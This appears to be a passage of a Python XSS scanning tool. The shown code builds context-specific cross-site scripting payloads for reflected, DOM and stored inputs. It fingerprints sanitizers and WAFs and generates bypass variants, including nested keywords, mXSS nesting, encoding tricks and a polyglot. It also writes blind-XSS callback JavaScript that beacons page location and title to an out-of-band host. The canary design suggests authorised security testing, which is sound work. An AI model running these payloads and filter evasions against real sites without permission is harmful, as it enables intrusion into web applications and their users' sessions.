        if lt == -1:
            return "html"
        if body.startswith("<!--", lt):
            end = body.find("-->", lt + 4)
            if end == -1 or index < end + 3:
                return "comment"
            pos = end + 3
            continue
        match = _TAG_OPEN_RE.match(body, lt)
        if not match:
            pos = lt + 1
            continue
        closing, tag = match.group(1), match.group(2).lower()
        # Find the end of this tag, respecting quoted attribute values.
        i = match.end()
        quote_char: str | None = None
        while i < len(body):
            char = body[i]
            if quote_char:
                if char == quote_char:
                    quote_char = None
            elif char in "\"'":
                quote_char = char
            elif char == ">":
                break
            i += 1
        tag_end = i  # index of '>' or len(body)
        if index <= tag_end:
            if closing:
                return "unknown"
            return _tag_subcontext(body[lt:index])
        if not closing and tag in _RAWTEXT_TAGS \
                and not body[lt:tag_end].rstrip().endswith("/"):
            close_at = body.lower().find(f"</{tag}", tag_end + 1)
            if close_at == -1 or index < close_at:
                return tag
            pos = close_at
            continue
        pos = tag_end + 1
    return "html"


def analyze_reflection(body: str, marker: str) -> dict[str, Any]:
    """Contexts and per-char raw/encoded/stripped for a probe reflection.

    The probe value is ``marker + PROBE_CHARS + marker``; the segment
    between the first two marker occurrences shows how the special
    characters came back.
    """
    occurrences = [m.start() for m in re.finditer(re.escape(marker), body)]
    contexts: list[str] = []
    # Bound context classification: each scan walks the body from the start,
    # so a body repeating the marker thousands of times was quadratic.
    for at in occurrences[:16]:
        context = classify_context(body, at)
        if context not in contexts:
            contexts.append(context)
    chars: dict[str, str] = {}
    if len(occurrences) >= 2:
        segment = body[occurrences[0] + len(marker):occurrences[1]]
        lowered = segment.lower()
        for char in PROBE_CHARS:
            if char in segment:
                chars[char] = "raw"
            elif any(form in lowered for form in _ENCODED_FORMS[char]):
                chars[char] = "encoded"
            else:
                chars[char] = "stripped"
    return {"reflected": bool(occurrences), "occurrences": len(occurrences),
            "contexts": contexts, "chars": chars}


# --------------------------------------------------------------------------
# Payload ladder
# --------------------------------------------------------------------------

def payloads_for_context(context: str, nonce: str) -> list[dict[str, str]]:
    """Deterministic payload templates for one reflection context.

    Every payload embeds ``xss_canary_js(nonce)``; the canary JS is
    single-quote-only by design, so templates wrap it in double-quoted
    event-handler attributes or break out to a fresh tag first.
    """
    js = xss_canary_js(nonce)
    svg = f'<svg onload="{js}">'
    img = f'<img src=x onerror="{js}">'
    ladders: dict[str, list[tuple[str, str]]] = {
        "html": [("svg-onload", svg), ("img-onerror", img),
                 ("details-ontoggle",
                  f'<details open ontoggle="{js}">x</details>'),
                 ("script-tag", f"<script>{js}</script>")],
        "attr-dq": [("dq-breakout-svg", f'">{svg}'),
                    ("dq-breakout-img", f'">{img}'),
                    ("dq-autofocus",
                     f'" autofocus onfocus="{js}" x="')],
        "attr-sq": [("sq-breakout-svg", f"'>{svg}"),
                    ("sq-breakout-img", f"'>{img}"),
                    ("sq-autofocus",
                     f"' autofocus onfocus=\"{js}\" x='")],
        "attr-unquoted": [("unquoted-autofocus",
                           f'x autofocus onfocus="{js}"'),
                          ("unquoted-breakout-svg", f">{svg}")],
        "script": [("script-close-svg", f"</script>{svg}"),
                   ("script-sq-string", f"';{js};//"),
                   ("script-dq-string", f'";{js};//')],
        "style": [("style-close-svg", f"</style>{svg}")],
        "textarea": [("textarea-close-svg", f"</textarea>{svg}")],
        "title": [("title-close-svg", f"</title>{svg}")],
        "comment": [("comment-close-svg", f"-->{svg}")],
        "unknown": [("svg-onload", svg), ("img-onerror", img)],
    }
    return [{"name": name, "payload": payload}
            for name, payload in ladders.get(context, ladders["unknown"])]


def _payload_reflects_raw(body: str, payload: str, nonce: str) -> bool:
    """HTTP prefilter: is the payload plausibly executable as reflected?"""
    if payload in body:
        return True
    # Minor server-side normalization (attribute order, spacing) can break
    # the exact match; nonce plus a raw tag opener still justifies a
    # browser confirm, which is the real gate.
    return nonce in body and ("<svg" in body or "<img" in body
                              or "<script" in body or "<details" in body)



# --------------------------------------------------------------------------
# SPA route discovery and DOM injection points (Phase 2)
# --------------------------------------------------------------------------

DOM_COMMON_PARAMS = ("q", "query", "search", "name", "id", "redirect",
                     "url", "next", "return")
_DOM_ROUTE_HINTS = ("search", "track", "error", "redirect", "login",
                    "forgot", "chat", "contact", "complain", "result",
                    "profile", "order")
_ROUTE_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9_\-./:]*$")
_PATH_DEF_RE = re.compile(r"path\s*:\s*[`'\"]([^`'\"]*)[`'\"]")
_HASH_ROUTE_RE = re.compile(r"#/([A-Za-z0-9][A-Za-z0-9_\-./:]*)")
_NAVIGATE_RE = re.compile(
    r"navigate\(\[\s*[`'\"]/?([A-Za-z0-9][A-Za-z0-9_\-./:]*)[`'\"]")
_QUERY_PARAMS_OBJ_RE = re.compile(r"queryParams\s*:\s*\{([^}]*)\}")
_QUERY_PARAM_KEY_RE = re.compile(r"([A-Za-z_$][A-Za-z0-9_$]*)\s*:")
_QUERY_PARAM_READ_RE = re.compile(
    r"queryParams(?:\.([A-Za-z_$][A-Za-z0-9_$]*)|\[\s*[`'\"]([A-Za-z0-9_$]+)[`'\"]\s*\])")
_API_PATH_RE = re.compile(r"[`'\"](/(?:rest|api)/[^`'\"\s$]*)[`'\"]")


def _valid_route(route: str) -> bool:
    route = route.strip().strip("/")
    if not route or route == "**" or len(route) > 80:
        return False
    if route.startswith(("engine.io", "socket.io")):
        return False
    return bool(_ROUTE_RE.match(route)) and ".." not in route


def mine_routes_from_bundle(text: str) -> dict[str, Any]:
    """Mine SPA routes, route-param associations, and API paths from JS.

    Handles Angular-style bundles: ``path:`search``` route definitions,
    ``navigate([`/search`], {queryParams:{q:t}})`` associations (the
    queryParams object may sit in a nearby variable assignment, so a
    window around each navigate call is searched), ``queryParams.q``
    reads, hash-route strings, and ``/rest/...`` API path strings.
    """
    routes: set[str] = set()
    route_params: dict[str, set[str]] = {}
    global_params: set[str] = set()
    api_paths: set[str] = set()
    for match in _PATH_DEF_RE.finditer(text):
        route = match.group(1).strip().strip("/")
        if _valid_route(route):
            routes.add(route)
    for match in _HASH_ROUTE_RE.finditer(text):
        route = match.group(1).strip().strip("/")
        if _valid_route(route):
            routes.add(route)
    for match in _QUERY_PARAM_READ_RE.finditer(text):
        name = match.group(1) or match.group(2)
        if name and name not in ("subscribe", "snapshot"):
            global_params.add(name)
    navigates: list[tuple[int, str]] = []
    for match in _NAVIGATE_RE.finditer(text):
        route = match.group(1).strip().strip("/")
        if not _valid_route(route):
            continue
        routes.add(route)
        navigates.append((match.start(), route))
    navigates.sort(key=lambda item: item[0])
    navigate_positions = [position for position, _route in navigates]
    # Each queryParams object belongs to its nearest navigate call, so
    # neighbouring routes do not inherit each other's parameters. The
    # object may sit in a variable assignment just before the call.
    for obj in _QUERY_PARAMS_OBJ_RE.finditer(text):
        keys = _QUERY_PARAM_KEY_RE.findall(obj.group(1))
        global_params.update(keys)
        if not navigates:
            continue
        position = bisect.bisect_left(navigate_positions, obj.start())
        best: tuple[int, str] | None = None
        for candidate in (position - 1, position):
            if 0 <= candidate < len(navigates):
                pos, route = navigates[candidate]
                if best is None or abs(pos - obj.start()) < best[0]:
                    best = (abs(pos - obj.start()), route)
        if best is not None and best[0] <= 400:
            route_params.setdefault(best[1], set()).update(keys)
    for match in _API_PATH_RE.finditer(text):
        api_paths.add(match.group(1).split("?")[0][:120])
    return {"routes": routes, "route_params": route_params,
            "global_params": global_params, "api_paths": api_paths}


@dataclass
class DomPoint:
    base_url: str  # scheme://host[:port]/path, no query/fragment
    route: str  # SPA route without leading slash, may be ""
    param: str | None  # None means plain fragment value
    location: str  # dom-fragment-query | dom-fragment | dom-query
    source: str = "bundle"  # bundle-assoc | bundle | rendered | common

    @property
    def template(self) -> str:
        if self.location == "dom-query":
            return f"{self.base_url}#{self.route}" if self.route \
                else self.base_url
        return f"{self.base_url}#/{self.route}"

    @property
    def key(self) -> tuple[str, str, str, str]:
        return (self.base_url, self.route, self.param or "", self.location)

    def build_url(self, value: str) -> str:
        encoded = quote(value, safe="")
        if self.location == "dom-fragment":
            return f"{self.base_url}#/{self.route}/{encoded}" \
                if self.route else f"{self.base_url}#{encoded}"
        if self.location == "dom-query":
            url = f"{self.base_url}?{self.param}={encoded}"
            return url + (f"#/{self.route}" if self.route else "")
        return f"{self.base_url}#/{self.route}?{self.param}={encoded}"


def dom_payloads(nonce: str) -> list[dict[str, str]]:
    """Deterministic DOM-sink payload ladder embedding the canary JS.

    Covers innerHTML-style sinks (img/svg/details/autofocus), the
    Angular bypassSecurityTrustHtml iframe javascript: sink, and a
    math/annotation-xml mXSS-flavoured variant. Canary JS is
    single-quote-only, so it sits safely inside double-quoted handler
    attributes and javascript: URLs.
    """
    js = xss_canary_js(nonce)
    entries = [
        ("dom-img-onerror", f'<img src=x onerror="{js}">'),
        ("dom-svg-onload", f'<svg onload="{js}">'),
        ("dom-iframe-javascript",
         f'<iframe src="javascript:{js}"></iframe>'),
        ("dom-details-ontoggle",
         f'<details open ontoggle="{js}">x</details>'),
        ("dom-autofocus-onfocus",
         f'<input autofocus onfocus="{js}">'),
        ("dom-math-annotation",
         f'<math><annotation-xml encoding="text/html">'
         f'<img src=x onerror="{js}"></annotation-xml></math>'),
        ("dom-video-source-onerror",
         f'<video><source onerror="{js}"></video>'),
        ("dom-body-onload", f'<body onload="{js}">'),
    ]
    return [{"name": name, "payload": payload} for name, payload in entries]



# --------------------------------------------------------------------------
# Phase 5: filter fingerprinting and tier-2 bypass variants
# --------------------------------------------------------------------------

_FILTER_KEYWORDS = ("script", "onerror", "onload", "ontoggle",
                    "onfocus", "javascript:", "svg", "img", "iframe",
                    "details", "alert")
_BLOCK_STATUSES = (403, 406, 429)


def profile_filter(observations: list[dict[str, Any]],
                   chars: dict[str, str] | None = None,
                   benign_status: int | None = None) -> dict[str, Any]:
    """Fingerprint a sanitizer/WAF from tier-1 attempt outcomes.

    Each observation: {payload, status, body, nonce}. Classification
    is evidence-based: a trait is only set when an observation shows
    it, so variant generation stays conditioned on what the filter
    actually did instead of spraying every mutation family.
    """
    profile: dict[str, Any] = {
        "chars": dict(chars or {}),
        "tags": "unknown",  # raw | stripped | encoded | unknown
        "event_handlers_removed": False,
        "keywords_removed": [],
        "blocked_statuses": [],
        "waf_blocked": False,
        "truncated": False,
        "quotes": "unknown",
        "observations": len(observations),
    }
    blocked = sorted({int(o["status"]) for o in observations
                      if int(o.get("status") or 0) in _BLOCK_STATUSES})
    profile["blocked_statuses"] = blocked
    # WAF block: payloads blocked while a benign value was served.
    profile["waf_blocked"] = bool(blocked) and (
        benign_status is None or benign_status < 400)
    for obs in observations:
        payload = str(obs.get("payload") or "")
        body = str(obs.get("body") or "")
        nonce = str(obs.get("nonce") or "")
        if not body or (nonce and nonce not in body):
            continue
        lowered = body.lower()
        sent_lower = payload.lower()
        if "<svg" in sent_lower or "<img" in sent_lower \
                or "<script" in sent_lower or "<details" in sent_lower:
            if any(tag in lowered for tag in
                   ("<svg", "<img", "<script", "<details", "<iframe")):
                profile["tags"] = "raw"
            elif "&lt;svg" in lowered or "&lt;img" in lowered \
                    or "&#60;" in lowered or "&lt;script" in lowered:
                if profile["tags"] != "raw":
                    profile["tags"] = "encoded"
            elif profile["tags"] == "unknown":
                profile["tags"] = "stripped"
        # Tag survived but its handler did not.
        for tag, handler in (("<svg", "onload"), ("<img", "onerror"),
                             ("<details", "ontoggle"),
                             ("<input", "onfocus")):
            if tag in sent_lower and handler in sent_lower \
                    and tag in lowered and handler not in lowered:
                profile["event_handlers_removed"] = True
        # Keyword present in what we sent, absent from what came
        # back, while the nonce survived: naive removal observed.
        # Only meaningful when brackets survived raw; a full tag
        # strip removes keywords as a side effect, not removal.
        if profile["tags"] == "raw":
            for keyword in _FILTER_KEYWORDS:
                if keyword in sent_lower and keyword not in lowered \
                        and keyword not in profile["keywords_removed"]:
                    profile["keywords_removed"].append(keyword)
        # Truncation: nonce near the payload tail never came back
        # whole, or the reflected segment is much shorter.
        if nonce and payload.rstrip().endswith(nonce) \
                and nonce not in body:
            profile["truncated"] = True
    if chars:
        if chars.get("<") == "encoded" and profile["tags"] == "unknown":
            profile["tags"] = "encoded"
        if chars.get('"') == "encoded" or chars.get("'") == "encoded":
            profile["quotes"] = "encoded"
        elif chars.get('"') == "stripped" or chars.get("'") == "stripped":
            profile["quotes"] = "stripped"
        elif chars.get('"') == "raw":
            profile["quotes"] = "raw"
    profile["keywords_removed"] = sorted(profile["keywords_removed"])
    return profile


def bypass_payloads(context: str, nonce: str,
                    profile: dict[str, Any] | None = None
                    ) -> list[dict[str, str]]:
    """Tier-2 mutation variants conditioned on the filter profile.

    Ordered cheapest/most-likely first; the caller caps attempts.
    Nested-keyword reconstruction variants are generated only when
    keyword removal was actually observed. Every variant embeds the
    canary nonce and is named by technique.
    """
    profile = profile or {}
    js = xss_canary_js(nonce)
    entries: list[tuple[str, str]] = []
    seen: set[str] = set()

    def add(name: str, payload: str) -> None:
        if payload not in seen:
            seen.add(payload)
            entries.append((name, payload))

    tags = profile.get("tags")
    blocked = bool(profile.get("waf_blocked"))
    keywords_removed = list(profile.get("keywords_removed") or [])

    # Context breakouts first for attribute/script contexts.
    if context == "attr-dq":
        add("dq-slash-breakout", f'"/><svg/onload="{js}">')
        add("dq-backtick-breakout", f'`><svg onload="{js}">')
        add("dq-event-inject", f'" onmouseover="{js}" x="')
        add("dq-autofocus-slash", f'"/autofocus/onfocus="{js}"')
    elif context == "attr-sq":
        add("sq-slash-breakout", f"'/><svg/onload=\"{js}\">")
        add("sq-backtick-breakout", f"`><svg onload=\"{js}\">")
        add("sq-event-inject", f"' onmouseover=\"{js}\" x='")
    elif context == "attr-unquoted":
        add("unquoted-slash-event", f"x/onmouseover=\"{js}\"")
        add("unquoted-backtick-event", f"x`onmouseover=\"{js}\"")
        add("unquoted-breakout-slash", f"><svg/onload=\"{js}\">")
    elif context == "script":
        add("script-backtick", f"`;{js};//")
        add("script-comment-close", f"*/;{js};//")
        add("script-close-space", f"</script ><svg onload=\"{js}\">")
        add("script-close-slash", f"</script/><svg onload=\"{js}\">")
        add("script-line-separator", f"';\u2028{js};//")
    elif context in ("textarea", "title", "style", "comment"):
        closer = {"textarea": "</textarea>", "title": "</title>",
                  "style": "</style>", "comment": "-->"}[context]
        add(f"{context}-close-slash", f"{closer}<svg/onload=\"{js}\">")
        add(f"{context}-close-case",
            f"{closer.upper()}<svg onload=\"{js}\">")

    # Nested tag-open reconstruction: sanitizers that strip the
    # first tag occurrence leave the second half as a live tag,
    # e.g. <<script>script> -> <script>. Early when tags stripped.
    if tags in ("stripped", "unknown") or blocked:
        add("nested-script-open", f"<<script>script>{js}</script>")
        add("nested-svg-open", f"<<svg>svg onload=\"{js}\">")
        add("nested-img-open", f"<<img>img src=x onerror=\"{js}\">")
        add("nested-iframe-open",
            f"<<iframe>iframe src=\"javascript:{js}\"></iframe>")

    # Nested keyword reconstruction, only on observed removal:
    # removing the inner keyword once rejoins the outer halves.
    for keyword in keywords_removed:
        half = len(keyword) // 2
        nested = keyword[:half] + keyword + keyword[half:]
        if keyword == "script":
            add("nested-keyword-script", f"<{nested}>{js}</{nested}>")
        elif keyword in ("onerror", "onload", "ontoggle", "onfocus"):
            tag = {"onerror": "img src=x", "onload": "svg",
                   "ontoggle": "details open",
                   "onfocus": "input autofocus"}[keyword]
            add(f"nested-keyword-{keyword}",
                f"<{tag} {nested}=\"{js}\">")
        elif keyword == "javascript:":
            nested_js = "javas" + "javascript:" + "cript:"
            add("nested-keyword-javascript",
                f'<iframe src="{nested_js}{js}"></iframe>')
        elif keyword in ("svg", "img", "iframe", "details"):
            add(f"nested-keyword-{keyword}",
                f"<{nested} onload=\"{js}\">" if keyword == "svg"
                else f"<{nested} src=x onerror=\"{js}\">"
                if keyword == "img"
                else f"<{nested} open ontoggle=\"{js}\">x"
                if keyword == "details"
                else f"<{nested} src=\"javascript:{js}\"></{nested}>")

    # Case mixing and separator mutations (naive keyword/tag and
    # whitespace-sensitive filters, WAF signatures).
    add("case-mix-svg", f'<SvG OnLoAd="{js}">')
    add("case-mix-img", f'<ImG sRc=x OnErRoR="{js}">')
    add("slash-separator-svg", f'<svg/onload="{js}">')
    add("tab-separator-svg", f'<svg\tonload="{js}">')
    add("newline-separator-svg", f'<svg\nonload="{js}">')
    add("formfeed-separator-svg", f'<svg\fonload="{js}">')
    add("slash-separator-details", f'<details/open/ontoggle="{js}">x')
    add("equals-spacing-svg", f'<svg onload = "{js}">')
    add("unquoted-handler-svg", f"<svg onload={js}>")
    add("backtick-handler-svg", f"<svg onload=`{js}`>")

    # Alternative tags/events when common ones are stripped.
    add("alt-math-annotation",
        f'<math><annotation-xml encoding="text/html">'
        f'<img src=x onerror="{js}"></annotation-xml></math>')
    add("alt-video-source", f'<video><source onerror="{js}"></video>')
    add("alt-audio-onerror", f'<audio src=x onerror="{js}">')
    add("alt-body-onload", f'<body onload="{js}">')
    add("alt-select-autofocus",
        f'<select autofocus onfocus="{js}"><option>x</option></select>')
    add("alt-textarea-autofocus",
        f'<textarea autofocus onfocus="{js}"></textarea>')
    add("alt-form-button",
        f'<form><button formaction="javascript:{js}">x</button></form>')
    add("alt-iframe-srcdoc",
        f'<iframe srcdoc="<svg onload=&quot;{js}&quot;>"></iframe>')
    add("alt-object-data",
        f'<object data="javascript:{js}"></object>')
    add("alt-marquee-onstart", f'<marquee onstart="{js}">x</marquee>')
    add("alt-details-ontoggle",
        f'<details open ontoggle="{js}">x</details>')
    add("alt-input-autofocus", f'<input autofocus onfocus="{js}">')

    # javascript: URI entity/control-char variants for iframe/href
    # style sinks that decode entities before scheme checks.
    add("js-uri-entity-tab",
        f'<iframe src="jav&#x09;ascript:{js}"></iframe>')
    add("js-uri-entity-newline",
        f'<iframe src="jav&#x0a;ascript:{js}"></iframe>')
    add("js-uri-case", f'<iframe src="JaVaScRiPt:{js}"></iframe>')
    add("js-uri-leading-space",
        f'<iframe src=" javascript:{js}"></iframe>')

    # mXSS-style foreign-content nesting (sanitizer/browser parse
    # differential), then encoding variants for double-decode or
    # entity-decoding contexts and WAF signature evasion.
    add("mxss-math-mtext",
        f'<math><mtext><table><mglyph><style><!--</style>'
        f'<img title="--><img src=1 onerror=\'{js}\'">')
    add("mxss-form-math",
        f'<form><math><mtext></form><form><mglyph><style></math>'
        f'<img src onerror="{js}">')
    if blocked or tags == "encoded":
        add("entity-encoded-svg",
            f'&lt;svg onload=&quot;{js}&quot;&gt;')
        add("url-double-encoded-svg",
            "%253Csvg%2520onload%253D%2522"
            + quote(js, safe="") + "%2522%253E")
        add("url-encoded-svg",
            "%3Csvg%20onload%3D%22" + quote(js, safe="") + "%22%3E")

    # Polyglot last: covers several contexts at once, long and
    # noisy, so it only runs when cheaper variants failed.
    add("polyglot",
        f"jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk={js} )//"
        f"%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>"
        f"\\x3csVg/<sVg/oNloAd={js}//>\\x3e")
    return [{"name": f"bypass-{name}", "payload": payload,
             "technique": name} for name, payload in entries]



# --------------------------------------------------------------------------
# Phase 4: API/JSON stored lane discovery and classification
# --------------------------------------------------------------------------

_API_CONTENT_HINTS = (
    "feedback", "comment", "review", "complaint", "message", "profile",
    "post", "note", "description", "bio", "about", "contact", "support",
    "ticket", "forum", "blog", "article", "guestbook", "wall", "chat",
    "username", "displayname", "display-name", "nickname",
)
_API_SENSITIVE_HINTS = (
    "payment", "checkout", "order", "basket", "cart", "wallet",
    "transfer", "admin", "delete", "password", "reset", "totp",
    "two-factor", "deluxe", "coupon", "voucher", "address", "card",
    "bank", "invoice", "refund", "upload", "file", "captcha",
    "security-question", "securityquestion", "forgot", "oauth",
    "like", "vote", "quantity", "price", "product", "search",
    "login", "logout", "register", "signup", "sign-up", "auth",
    "token", "session", "whoami", "authentication", "metrics",
    "configuration", "challenge", "score", "language", "country",
)
# product search etc are read surfaces; reviews under products are the
# exception handled by the content-hint check order below.
_API_FIELD_HINTS = (
    "comment", "message", "body", "text", "content", "description",
    "title", "name", "username", "bio", "about", "feedback", "review",
    "complaint", "caption", "summary", "note",
)
_API_FIELD_SKIP = (
    "id", "userid", "user_id", "authorid", "password", "email",
    "token", "rating", "captcha", "file", "image", "url", "link",
    "price", "quantity", "likescount", "likedby", "createdat",
    "updatedat", "role", "isadmin",
)
_OPENAPI_PATHS = (
    "/openapi.json", "/swagger.json", "/api/openapi.json",
    "/api/swagger.json", "/v3/api-docs", "/api-docs", "/api/docs",
    "/swagger/v1/swagger.json", "/.well-known/openapi.json",
)


@dataclass
class ApiEndpoint:
    method: str
    path: str  # path template, may contain {id} / :id segments
    source: str  # bundle | network | openapi | config | heuristic
    fields: list[str] = field(default_factory=list)
    schema_fields: dict[str, str] = field(default_factory=dict)
    required: list[str] = field(default_factory=list)
    render_routes: list[str] = field(default_factory=list)
    kind: str = "content"  # content | register | login

    @property
    def key(self) -> tuple[str, str]:
        return (self.method, self.path)

    def url(self, base: str, path_id: str = "1") -> str:
        path = re.sub(r"\{[^}]+\}", path_id, self.path)
        path = re.sub(r":[A-Za-z_][A-Za-z0-9_]*", path_id, path)
        return urljoin(base, path)

    def public(self) -> dict[str, Any]:
        return {"method": self.method, "path": self.path,
                "source": self.source, "fields": list(self.fields),
                "kind": self.kind}


def _api_path_words(path: str) -> str:
    return re.sub(r"[^a-z0-9]+", "-", path.lower()).strip("-")


def classify_api_endpoint(method: str, path: str,
                          schema_fields: dict[str, str] | None = None
                          ) -> str | None:
    """Classify an API path: content, register, login, or None (skip).

    Content means a create/update endpoint whose path or schema
    suggests user-authored text that other users may render. Payment,
    order, admin, auth-adjacent, and other sensitive surfaces are
    skipped even when a content word appears.
    """
    method = method.upper()
    words = _api_path_words(path)
    segments = [seg for seg in words.split("-") if seg]
    if method not in ("POST", "PUT", "PATCH"):
        return None
    if any(seg == "login" or seg.startswith("login-")
           or seg in ("signin", "sign-in") for seg in segments) \
            or "sign-in" in words:
        return "login"
    if any(seg in ("register", "signup") or seg.startswith("register-")
           for seg in segments) or "sign-up" in words:
        return "register"
    # User collection create is the classic registration shape
    # (POST /api/Users); profile-ish user updates stay content below.
    if method == "POST" and segments and segments[-1] in ("users", "user"):
        return "register"
    content_path = any(
        any(seg == hint or (len(hint) >= 5 and seg.startswith(hint))
            for seg in segments)
        for hint in _API_CONTENT_HINTS)
    schema_text_fields = [
        name for name, ftype in (schema_fields or {}).items()
        if ftype in ("string", "") and _api_field_injectable(name)]
    if not content_path and not schema_text_fields:
        return None
    # Sensitive wins, except a content sub-resource under a sensitive
    # parent (POST /rest/products/1/reviews is a review, not a product
    # mutation): the last content segment decides.
    def hint_at(hint: str) -> int:
        # Segment-aware: "profile" must not match "file", while
        # "feedbacks" still matches "feedback" as a segment prefix.
        best = -1
        for segment in segments:
            prefix_ok = len(hint) >= 5 and segment.startswith(hint)
            if segment == hint or prefix_ok \
                    or hint.startswith(segment) and len(segment) >= 4:
                best = max(best, words.rfind(segment))
        if "-" in hint and hint in words:
            best = max(best, words.rfind(hint))
        return best

    last_content_at = max(
        (hint_at(hint) for hint in _API_CONTENT_HINTS), default=-1)
    for hint in _API_SENSITIVE_HINTS:
        if hint_at(hint) > last_content_at:
            return None
    return "content"


def _api_field_injectable(name: str) -> bool:
    lowered = name.lower().replace("-", "").replace("_", "")
    if lowered in _API_FIELD_SKIP:
        return False
    if any(skip == lowered for skip in _API_FIELD_SKIP):
        return False
    return any(hint in lowered for hint in
               ("comment", "message", "body", "text", "content",
                "description", "title", "name", "bio", "about",
                "feedback", "review", "complaint", "caption",
                "summary", "note", "username"))


def api_fields_for(endpoint: ApiEndpoint) -> list[str]:
    """Injectable string fields: schema first, then path heuristics."""
    fields: list[str] = []
    for name in endpoint.fields:
        if _api_field_injectable(name) and name not in fields:
            fields.append(name)
    if fields:
        return fields[:4]
    words = _api_path_words(endpoint.path)
    guesses: list[str] = []
    if "feedback" in words:
        guesses = ["comment", "message"]
    elif "review" in words:
        guesses = ["message", "comment"]
    elif "complaint" in words:
        guesses = ["message", "comment"]
    elif "profile" in words or "username" in words or "user" in words:
        guesses = ["username", "name", "description"]
    elif "comment" in words:
        guesses = ["comment", "message", "body"]
    else:
        guesses = ["message", "comment", "description", "title",
                   "name", "body", "text", "content"]
    return guesses[:3]


def _resolve_schema(schema: Any, doc: dict[str, Any],
                    depth: int = 0) -> dict[str, Any]:
    if not isinstance(schema, dict) or depth > 4:
        return {}
    ref = schema.get("$ref")
    if isinstance(ref, str) and ref.startswith("#/"):
        node: Any = doc
        for part in ref[2:].split("/"):
            node = node.get(part) if isinstance(node, dict) else None
        return _resolve_schema(node, doc, depth + 1)
    merged: dict[str, Any] = dict(schema)
    for sub in schema.get("allOf") or []:
        resolved = _resolve_schema(sub, doc, depth + 1)
        props = dict(resolved.get("properties") or {})
        props.update(merged.get("properties") or {})
        merged["properties"] = props
        merged["required"] = list(resolved.get("required") or []) + \
            list(merged.get("required") or [])
    return merged


def parse_openapi(doc: Any, source: str = "openapi") -> list[ApiEndpoint]:
    """Endpoints with JSON body fields from an OpenAPI/Swagger doc."""
    endpoints: list[ApiEndpoint] = []
    if not isinstance(doc, dict):
        return endpoints
    paths = doc.get("paths")
    if not isinstance(paths, dict):
        return endpoints
    base_path = ""
    servers = doc.get("servers")
    if isinstance(servers, list) and servers and \
            isinstance(servers[0], dict):
        server_url = str(servers[0].get("url") or "")
        if server_url.startswith("/"):
            base_path = server_url.rstrip("/")
    if isinstance(doc.get("basePath"), str):
        base_path = doc["basePath"].rstrip("/")
    for path, operations in paths.items():
        if not isinstance(path, str) or not isinstance(operations, dict):
            continue
        full_path = base_path + (path if path.startswith("/")
                                 else "/" + path)
        for method, operation in operations.items():
            if str(method).lower() not in ("post", "put", "patch", "get"):
                continue
            if not isinstance(operation, dict):
                continue
            schema: dict[str, Any] = {}
            body = operation.get("requestBody") or {}
            content = body.get("content") or {} if isinstance(body, dict) \
                else {}
            for media in content.values() if isinstance(content, dict) \
                    else []:
                if isinstance(media, dict) and media.get("schema"):
                    schema = _resolve_schema(media["schema"], doc)
                    break
            if not schema:  # Swagger 2 body parameter
                for param in operation.get("parameters") or []:
                    if isinstance(param, dict) and \
                            param.get("in") == "body" and \
                            param.get("schema"):
                        schema = _resolve_schema(param["schema"], doc)
                        break
            properties = schema.get("properties") or {}
            schema_fields = {
                str(name): str((spec or {}).get("type") or "")
                if isinstance(spec, dict) else ""
                for name, spec in properties.items()}
            kind = classify_api_endpoint(
                str(method), full_path, schema_fields)
            if kind is None and str(method).lower() != "get":
                continue
            endpoints.append(ApiEndpoint(
                method=str(method).upper(), path=full_path,
                source=source,
                fields=sorted(schema_fields),
                schema_fields=schema_fields,
                required=[str(r) for r in schema.get("required") or []],
                kind=kind or "read"))
    return endpoints


def _find_token(payload: Any, depth: int = 0) -> str | None:
    """Bearer token from a login response, searched recursively."""
    if depth > 4:
        return None
    if isinstance(payload, dict):
        for key in ("token", "access_token", "accessToken", "jwt",
                    "authToken", "id_token"):
            value = payload.get(key)
            if isinstance(value, str) and len(value) >= 8:
                return value
        for value in payload.values():
            found = _find_token(value, depth + 1)
            if found:
                return found
    elif isinstance(payload, list):
        for item in payload:
            found = _find_token(item, depth + 1)
            if found:
                return found
    return None


def _find_id(payload: Any, depth: int = 0) -> Any:
    if depth > 4:
        return None
    if isinstance(payload, dict):
        for key in ("id", "UserId", "userId", "bid", "_id"):
            value = payload.get(key)
            if isinstance(value, (int, str)) and str(value):
                return value
        for value in payload.values():
            found = _find_id(value, depth + 1)
            if found is not None:
                return found
    elif isinstance(payload, list):
        for item in payload:
            found = _find_id(item, depth + 1)
            if found is not None:
                return found
    return None


# --------------------------------------------------------------------------
# Browser confirmation
# --------------------------------------------------------------------------

Confirmer = Callable[[str, str], dict[str, Any]]


# --------------------------------------------------------------------------
# Phase 6/7/8 helpers: blind, postMessage, header/cookie
# --------------------------------------------------------------------------

def blind_callback_js(oob_base: str, nonce: str) -> str:
    """Callback JS: nonce + domain/location/title/referrer only.

    Never cookies, tokens, or web storage. Single quotes only so the
    snippet survives double-quoted attribute contexts.
    """
    base = oob_base.rstrip("/")
    return (
        "var u='" + base + "/" + nonce + "?d='+encodeURIComponent("
        "document.domain)+'&l='+encodeURIComponent(location.href)"
        "+'&t='+encodeURIComponent(document.title)"
        "+'&r='+encodeURIComponent(document.referrer);"
        "try{navigator.sendBeacon(u)}catch(e){}"
        "var i=new Image();i.src=u;")


def blind_payloads(oob_base: str, nonce: str,
                   context: str = "html") -> list[dict[str, str]]:
    """Blind payload variants per context, fresh nonce embedded."""
    js = blind_callback_js(oob_base, nonce)
    base = oob_base.rstrip("/")
    script_src = (f"<script src='{base}/{nonce}.js'></script>")
    img = f"<img src=x onerror=\"{js}\">"
    svg = f"<svg onload=\"{js}\">"
    if context in ("attr-dq", "attr-sq", "attr-unquoted"):
        quote = '"' if context == "attr-dq" else "'"
        return [
            {"name": "blind-attr-breakout",
             "payload": f"{quote}><svg onload=\"{js}\">"},
            {"name": "blind-attr-event",
             "payload": f"{quote} onmouseover=\"{js}"},
        ]
    if context == "script":
        return [{"name": "blind-script", "payload": f"';{js}//"}]
    return [
        {"name": "blind-script-src", "payload": script_src},
        {"name": "blind-img-onerror", "payload": img},
        {"name": "blind-svg-onload", "payload": svg},
        {"name": "blind-details",
         "payload": f"<details open ontoggle=\"{js}\">x</details>"},
    ]


class OobListener:
    """Local blind-XSS callback listener (lab / self-hosted).

    Records nonce callbacks with source IP, UA, time, and the
    context query params the payload sent (domain/location/title/
    referrer). Appends JSONL to a state file so --blind-check can
    correlate late callbacks after the scan exits.
    """

    def __init__(self, port: int, state_path: Path | None = None):
        self.port = port
        self.state_path = state_path
